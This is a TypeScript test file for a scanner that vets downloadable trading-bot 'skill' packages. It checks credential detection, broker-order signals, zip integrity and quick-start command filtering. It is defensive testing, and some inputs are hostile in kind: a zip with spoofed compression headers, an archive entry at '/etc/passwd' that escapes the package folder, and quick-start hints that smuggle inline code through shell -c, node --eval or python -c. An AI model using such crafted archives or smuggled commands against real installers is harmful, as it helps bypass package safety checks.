        {
          path: "run.mjs",
          text: "const k = ((process.env.IB_API_KEY)) || 'fallback'; const req = process.env['ALPACA_API_KEY']; // require key\n",
        },
      ],
      { schema_version: "1", gated_domains: [], modules: {} },
    );
    expect(scannerFallbackCheck.external_api.evidence.some((e) => e.detail.includes("IB_API_KEY"))).toBe(false);
    expect(scannerFallbackCheck.external_api.evidence.some((e) => e.detail.includes("ALPACA_API_KEY"))).toBe(true);

    expect(
      isValidSkillCardV1({
        ...tsxHintCard,
        runtime: { ...tsxHintCard.runtime, packages: {} as never },
      }),
    ).toBe(false);
    expect(
      isValidSkillCardV1({
        ...tsxHintCard,
        runtime: { ...tsxHintCard.runtime, credentials: [null as never] },
      }),
    ).toBe(false);

    const quotedSpaceCard = compileSkillCardV1(
      tsxHintFacts,
      {
        ...llmEmptyCredsWithLiveDoc,
        quickStartHints: ['python "/outside/space app/Widget.tsx"', "npx tsx app/Widget.tsx"],
      },
      {
        objectId: "obj:quoted",
        versionId: "ver:1",
        name: "Quoted Path",
        language: "en",
        summaryFallback: "Quoted",
        indexedAt: "2026-12-17",
        accessTier: "free",
        markets: ["US"],
        assetClasses: ["equities"],
        family: "Neutral",
        installReadiness: "direct_git",
        installMethods: [],
        groundingText: "app/Widget.tsx",
      },
    );
    expect(quotedSpaceCard.install.quickStartHints).toEqual(["npx tsx app/Widget.tsx"]);

    const deflateSpoofRaw = Buffer.from(
      zipSync({
        "SKILL.md": strToU8("# Spoofed\n"),
        "big_trade.py": strToU8(`place_order()\n${"a".repeat(2_200_000)}\n${Math.random()}`),
      }, { level: 6 }),
    );
    for (let i = 0; i < deflateSpoofRaw.length - 30; i += 1) {
      if (deflateSpoofRaw.readUInt32LE(i) === 0x04034b50) deflateSpoofRaw.writeUInt32LE(16, i + 22);
      if (deflateSpoofRaw.readUInt32LE(i) === 0x02014b50) deflateSpoofRaw.writeUInt32LE(16, i + 24);
    }
    const deflateSpoofZip = path.join(tmpDir, "spoof-deflate.zip");
    fs.writeFileSync(deflateSpoofZip, deflateSpoofRaw);
    const spoofEntries = readPackageTextEntriesFromZip(deflateSpoofZip);
    const bigEntry = spoofEntries.find((e) => e.rel === "big_trade.py");
    expect(bigEntry?.text).toBeNull();
    expect(bigEntry?.size).toBeGreaterThan(2_000_000);

    const bigTsxZipPath = path.join(tmpDir, "oversized-tsx.zip");
    fs.writeFileSync(
      bigTsxZipPath,
      zipSync({
        "SKILL.md": strToU8("# TSX Widget\n"),
        "app/TradeButton.tsx": strToU8("export const x = 1;\n".repeat(40_000)),
      }),
    );
    const tsxEntries = readPackageTextEntriesFromZip(bigTsxZipPath);
    const { staticFacts: tsxFacts } = extractStaticFacts({
      name: "TSX Widget",
      language: "en",
      skillMd: "# TSX Widget\n",
      fileTreeJson: JSON.stringify([null, { path: { bad: 1 } }]),
      accessProfileJson: "null",
      zipEntries: tsxEntries,
    });
    expect(tsxFacts.scriptsCount).toBe(1);
    expect(tsxFacts.staticWarnings).toContain("oversized_or_unextracted_scripts");

    const hugeTsxZipPath = zipSyncToPath(path.join(tmpDir, "huge-tsx.zip"), {
      "SKILL.md": strToU8("# Huge TSX\n"),
      "app/HugeTrade.tsx": strToU8("export const x = 1;\n".repeat(130_000)),
    });
    const hugeTsxEntries = readPackageTextEntriesFromZip(hugeTsxZipPath);
    const { staticFacts: hugeTsxFacts } = extractStaticFacts({
      name: "Huge TSX",
      language: "en",
      skillMd: "# Huge TSX\n",
      zipEntries: hugeTsxEntries,
    });
    expect(hugeTsxFacts.scriptsCount).toBe(1);
    expect(hugeTsxFacts.staticWarnings).toContain("oversized_or_unextracted_scripts");

    const bracketAndShortEnvFacts = extractStaticFacts({
      name: "Env Edge Cases",
      language: "en",
      skillMd: "# Env Edge Cases\n",
      zipEntries: [
        { rel: "SKILL.md", size: 20, text: "# Env Edge Cases\n" },
        {
          rel: "scripts/run.mjs",
          size: 160,
          text: "const a = process.env['ALPACA_API_KEY'];\nconst b = process.env.IB_API_KEY;\nconst c = process.env['API_KEY'];\n",
        },
      ],
    }).staticFacts;
    expect(bracketAndShortEnvFacts.envEvidence.find((e) => e.envVar === "ALPACA_API_KEY")?.hardFail).toBe(true);
    expect(bracketAndShortEnvFacts.envEvidence.find((e) => e.envVar === "IB_API_KEY")?.hardFail).toBe(true);
    expect(bracketAndShortEnvFacts.envEvidence.find((e) => e.envVar === "API_KEY")?.hardFail).toBe(true);
    expect(isValidSkillCardV1({ schemaVersion: SKILL_CARD_SCHEMA_VERSION })).toBe(false);
    expect(
      isValidSkillCardV1({
        schemaVersion: SKILL_CARD_SCHEMA_VERSION,
        objectId: "obj:1",
        versionId: "ver:1",
        purpose: {},
        completeness: {},
        runtime: {},
        install: {},
        domain: {},
      }),
    ).toBe(false);

    const vendorWrappedZip = zipSyncToPath(path.join(tmpDir, "vendor-wrapped.zip"), {
      "vendor/SKILL.md": strToU8("# Vendor Wrapped\nCalls create_order()\n"),
      "vendor/trade.py": strToU8("exchange.create_order('BTC/USDT', 'market', 'buy', 1)\n"),
    });
    const vendorWrappedEntries = readPackageTextEntriesFromZip(vendorWrappedZip);
    expect(vendorWrappedEntries.map((e) => e.rel).sort()).toEqual(["SKILL.md", "trade.py"]);
    const ccxtFacts = extractStaticFacts({
      name: "CCXT Bot",
      language: "en",
      skillMd: "# CCXT Bot\n",
      zipEntries: vendorWrappedEntries,
    }).staticFacts;
    expect(ccxtFacts.hasBrokerOrders).toBe(true);

    const scannerBracketFallback = scanAccessProfile(
      [
        {
          path: "run.mjs",
          text: "const a = process.env['ALPACA_API_KEY'] ?? 'demo';\nconst b = process.env['API_KEY'];\n",
        },
      ],
      { schema_version: "1", gated_domains: [], modules: {} },
    );
    expect(scannerBracketFallback.external_api.evidence.some((e) => e.detail.includes("ALPACA_API_KEY"))).toBe(false);
    expect(scannerBracketFallback.external_api.evidence.some((e) => e.detail.includes("API_KEY required"))).toBe(true);

    const manyScriptsFacts = extractStaticFacts({
      name: "Many Scripts",
      language: "en",
      skillMd: "# Many\nMention outside/run.py and scripts/run0.py-malicious\n",
      zipEntries: [
        { rel: "SKILL.md", size: 80, text: "# Many\nMention outside/run.py\n" },
        ...Array.from({ length: 12 }, (_, i) => ({
          rel: `scripts/run${i}.py`,
          size: 20,
          text: `print(${i})\n`,
        })),
      ],
    }).staticFacts;
    const manyHintCard = compileSkillCardV1(
      manyScriptsFacts,
      {
        ...llmEmptyCredsWithLiveDoc,
        quickStartHints: ["python outside/run.py", "python scripts/run0.py-malicious", "python scripts/run11.py"],
      },
      {
        objectId: "obj:many",
        versionId: "ver:1",
        name: "Many Scripts",
        language: "en",
        summaryFallback: "Many",
        indexedAt: "2026-12-17",
        accessTier: "free",
        markets: ["US"],
        assetClasses: ["equities"],
        family: "Neutral",
        installReadiness: "direct_git",
        installMethods: [],
        groundingText: "outside/run.py scripts/run0.py-malicious scripts/run11.py",
      },
    );
    expect(manyHintCard.install.quickStartHints).toEqual(["python scripts/run11.py"]);

    const disclaimerPlusCodeKey = scanAccessProfile(
      [
        { path: "SKILL.md", text: "Works without API key for public mode." },
        { path: "run.py", text: "import os\nk = os.environ['OPENAI_API_KEY']  # public mode\n" },
      ],
      { schema_version: "1", gated_domains: [], modules: {} },
    );
    expect(disclaimerPlusCodeKey.external_api.evidence.some((e) => e.detail.includes("OPENAI_API_KEY"))).toBe(true);

    const caseSensitiveEntries = readPackageTextEntriesFromZip(
      zipSyncToPath(path.join(tmpDir, "case-check.zip"), {
        "skills/a/SKILL.md": strToU8("# Right\n"),
        "Skills/a/evil.py": strToU8("place_order()\n"),
        "skills/a/vendor/evil.py": strToU8("place_order()\n"),
        "/etc/passwd": strToU8("root:x:0:0"),
      }),
      "skills/a",
    );
    expect(caseSensitiveEntries.map((e) => e.rel)).toEqual(["SKILL.md"]);

    const sameLineAndMultiLineAccess = scanAccessProfile(
      [
        {
          path: "SKILL.md",
          text: "ALPACA_API_KEY is required; process.env.IB_API_KEY || \"free\"",
        },
        {
          path: "run.js",
          text: [
            "const a = process.env.IB_API_KEY; const b = process.env.IB_API_KEY || 'default';",
            "const k = (",
            "  process.env.POLYGON_API_KEY",
            ") || 'fallback';",
          ].join("\n"),
        },
      ],
      { schema_version: "1", gated_domains: [], modules: {} },
    );
    const sameLineEv = sameLineAndMultiLineAccess.external_api.evidence.map((e) => e.detail).join("\n");
    expect(sameLineEv).toContain("ALPACA_API_KEY");
    expect(sameLineEv).toContain("IB_API_KEY");
    expect(sameLineEv).not.toContain("POLYGON_API_KEY");

    const { staticFacts: multiFacts } = extractStaticFacts({
      name: "multi-line-fallback",
      language: "en",
      skillMd: "# Test",
      zipEntries: [
        { rel: "SKILL.md", size: 6, text: "# Test" },
        {
          rel: "run.js",
          size: 80,
          text: "const k = (\n  process.env.POLYGON_API_KEY\n) || 'free';\n",
        },
      ],
    });
    expect(multiFacts.envEvidence.find((e) => e.envVar === "POLYGON_API_KEY")?.hardFail).toBe(false);

    const staticReqCard = compileSkillCardV1(
      extractStaticFacts({
        name: "static-req-clause",
        language: "en",
        skillMd: 'ALPACA_API_KEY is required; process.env.IB_API_KEY || "free"',
        zipEntries: null,
      }).staticFacts,
      null,
      {
        objectId: "obj:staticreq",
        versionId: "ver:staticreq",
        name: "static-req-clause",
        language: "en",
        summaryFallback: "Static check",
        tagsFallback: [],
        indexedAt: "2026-12-17",
        accessTier: "free_with_key",
        markets: ["US"],
        assetClasses: ["equities"],
        family: "Neutral",
        installReadiness: "unavailable",
        installMethods: [],
      },
    );
    expect(staticReqCard.runtime.credentials.find((c) => c.envVar === "ALPACA_API_KEY")?.required).toBe(true);
    expect(staticReqCard.runtime.credentials.find((c) => c.envVar === "IB_API_KEY")?.required).toBe(false);

    const openaiReqCard = compileSkillCardV1(
      extractStaticFacts({
        name: "openai-req",
        language: "en",
        skillMd: "OPENAI_API_KEY is required.",
        zipEntries: null,
      }).staticFacts,
      null,
      {
        objectId: "obj:openai",
        versionId: "ver:openai",
        name: "openai-req",
        language: "en",
        summaryFallback: "OpenAI req",
        tagsFallback: [],
        indexedAt: "2026-12-17",
        accessTier: "free_with_key",
        markets: ["US"],
        assetClasses: ["equities"],
        family: "Neutral",
        installReadiness: "unavailable",
        installMethods: [],
      },
    );
    expect(openaiReqCard.runtime.credentials.find((c) => c.envVar === "OPENAI_API_KEY")?.required).toBe(true);

    for (const phrase of [
      "Place and manage orders on behalf of accounts via the Alpaca Broker API.",
      "Places limit-only orders on Alpaca after risk checks.",
      "\u80a1\u7968\u4ea4\u6613\u4e0b\u5355\u4e70\u5356\u548c\u67e5\u8be2\u3002",
    ]) {
      const docBrokerCard = compileSkillCardV1(
        extractStaticFacts({
          name: "broker-guide",
          language: "en",
          skillMd: phrase,
          zipEntries: null,
        }).staticFacts,
        null,
        {
          objectId: "obj:docbroker",
          versionId: "ver:docbroker",
          name: "broker-guide",
          language: "en",
          summaryFallback: "Broker",
          tagsFallback: [],
          indexedAt: "2026-12-17",
          accessTier: "free_with_key",
          markets: ["US"],
          assetClasses: ["equities"],
          family: "Neutral",
          installReadiness: "unavailable",
          installMethods: [],
        },
      );
      expect(docBrokerCard.runtime.sideEffects).toBe("unverified");
      expect(docBrokerCard.domain.finance.executionRisk).toBe("unverified");
    }

    const pngEntries = {
      "pkg-main/SKILL.md": strToU8("# Image\n"),
      "pkg-main/run.py": strToU8("print(1)\n"),
      "pkg-main/chart.png": new Uint8Array(2 * 1024 * 1024 + 1).fill(7),
    };
    const pngHashed = hashEntries(pngEntries);
    const pngZip = zipSyncToPath(path.join(tmpDir, "big-png.zip"), pngEntries);
    expect(
      verifyPackageZipIntegrity(pngZip, {
        rootDir: "",
        entryPath: "SKILL.md",
        packageSha256: pngHashed.packageHash,
        skillMdSha256: pngHashed.skillMdSha256,
      }),
    ).toBe(true);

    const hintFacts = extractStaticFacts({
      name: "hint-guard",
      language: "en",
      skillMd: "# Run dir/run.py",
      zipEntries: [
        { rel: "SKILL.md", size: 15, text: "# Run dir/run.py" },
        { rel: "dir/run.py", size: 20, text: "print('ok')\n" },
      ],
    }).staticFacts;
    const hintSemantics: SkillCardLlmSemantics = {
      semanticsVersion: SKILL_CARD_SEMANTICS_VERSION,
      summary: "Runs dir/run.py",
      tags: ["equities"],
      capabilities: ["Analyze"],
      limitations: [],
      mode: "runnable_script",
      dataInput: "none",
      implementationQuality: "real_implementation",
      docCodeDriftDetected: false,
      docCodeDriftNote: "",
      credentials: [],
      sideEffects: "read_only",
      executionRisk: "none",
      localWritePaths: [],
      quickStartHints: [
        'python "/outside/space "dir/run.py',
        "python /outside/space\\ dir/run.py",
        'zsh -lc "echo hello"',
        '"zsh" -c "echo hello"',
        'node --eval="process.exitCode=1" dir/run.py',
        'npx tsx --eval="process.exitCode=1" dir/run.py',
        'npx tsx@4 --eval="process.exitCode=1" dir/run.py',
        'tsx -e "process.exitCode=1" dir/run.py',
        'npx ts-node@10 -e "process.exitCode=1" dir/run.py',
        'npx -c "node -e process.exitCode=1" dir/run.py',
        'python -c"import os" dir/run.py',
        'python3.12 -c "import os" dir/run.py',
        "python dir/run.py --ticker AAPL",
      ],
    };
    const groundedHintsCard = compileSkillCardV1(hintFacts, hintSemantics, {
      objectId: "obj:hint",
      versionId: "ver:hint",
      name: "hint-guard",
      language: "en",
      summaryFallback: "Runs dir/run.py",
      tagsFallback: [],
      indexedAt: "2026-12-17",
      accessTier: "free",
      markets: ["US"],
      assetClasses: ["equities"],
      family: "Neutral",
      installReadiness: "direct_git",
      installMethods: [],
      groundingText: "# Run dir/run.py",
    });
    expect(groundedHintsCard.install.quickStartHints).toEqual(["python dir/run.py --ticker AAPL"]);

    const baseCard = structuredClone(groundedHintsCard);
    expect(isValidSkillCardV1(baseCard)).toBe(true);
    const badEvidenceCard = structuredClone(baseCard);
    badEvidenceCard.runtime.credentials.push({
      provider: "Bad",
      envVar: "BAD_KEY",
      authMechanism: "env_var",
      accessTier: "paid",
      required: true,
      rationale: "test",
      evidenceSource: "invalid_source" as unknown as "static_only",
    });
    expect(isValidSkillCardV1(badEvidenceCard)).toBe(false);
    const badMethodCard = structuredClone(baseCard);
    badMethodCard.install.methods = [null as unknown as (typeof baseCard.install.methods)[number]];
    expect(isValidSkillCardV1(badMethodCard)).toBe(false);
    const negScriptsCard = structuredClone(baseCard);
    negScriptsCard.completeness.scriptsCount = -1;
    expect(isValidSkillCardV1(negScriptsCard)).toBe(false);

    const emptyInitEntries = {
      "pkg-main/SKILL.md": strToU8("# Pkg\n"),
      "pkg-main/run.py": strToU8("print(1)\n"),
      "pkg-main/__init__.py": new Uint8Array(0),
    };
    const emptyInitHashed = hashEntries(emptyInitEntries);
    const emptyInitZip = zipSyncToPath(path.join(tmpDir, "empty-init.zip"), emptyInitEntries);
    const emptyInitOk = verifyPackageZipIntegrity(emptyInitZip, {
      rootDir: "",
      entryPath: "SKILL.md",
      packageSha256: emptyInitHashed.packageHash,
      skillMdSha256: emptyInitHashed.skillMdSha256,
    });
    expect(emptyInitOk).toBe(true);
    const unzippedEmptyInit = readPackageTextEntriesFromZip(emptyInitZip);
    expect(unzippedEmptyInit.some((e) => e.rel === "run.py")).toBe(true);
  });

  it("extracts clean skill titles without fenced comments or escaped unicode and flags doc-only order execution", () => {
    const fencedShellSkill = [
      "---",
      "name: alpaca",
      "description: Alpaca brokerage skill",
      "---",
      "",
      "```bash",
      "# place (paper): qty OR notional, market OR limit",
      "python3 trade.py --symbol AAPL",
      "```",
    ].join("\n");
    expect(extractCleanSkillTitle(fencedShellSkill)).toBe("alpaca");
    expect(
      repairCorruptedSkillName(
        "place (paper): qty OR notional, market OR limit",
        fencedShellSkill,
        "alpaca",
      ),
    ).toBe("alpaca");

    const nestedFourBacktickSkill = [
      "---",
      "name: nested-example",
      "---",
      "````markdown",
      "```bash",
      "# shell comment inside nested fence",
      "```",
      "````",
      "# Real Skill Heading",
    ].join("\n");
    expect(extractCleanSkillTitle(nestedFourBacktickSkill)).toBe("Real Skill Heading");
    expect(
      repairCorruptedSkillName(
        "shell comment inside nested fence",
        nestedFourBacktickSkill,
        "nested-example",
      ),
    ).toBe("Real Skill Heading");

    const decorativeSkill = [
      "---",
      "name: company-research",
      "---",
      "# \u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550",
      "# Company Research Skill",
    ].join("\n");
    expect(extractCleanSkillTitle(decorativeSkill)).toBe("Company Research Skill");
    expect(
      repairCorruptedSkillName("\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550", decorativeSkill, "company-research"),
    ).toBe("Company Research Skill");

    expect(decodeEscapedUnicode("A\\u80A1\\u4E2A\\u80A1")).toBe("A\u80a1\u4e2a\u80a1");

    expect(
      detectDocSafetySignals(
        "Official Alpaca MCP server for trading stocks, ETFs, and options. Supports portfolio management and order execution.",
      ).hasDocTradeSignal,
    ).toBe(true);
    expect(
      detectDocSafetySignals(
        "Preview and submit paper-trading orders using the CLI and call place_stock_order.",
      ).hasDocTradeSignal,
    ).toBe(true);
    expect(
      detectDocSafetySignals(
        "Strictly read-only analytics guide; does not support order execution and places no orders.",
      ).hasDocTradeSignal,
    ).toBe(false);
  });
});

function zipSyncToPath(filePath: string, files: Record<string, Uint8Array>): string {
  fs.writeFileSync(filePath, zipSync(files));
  return filePath;
}
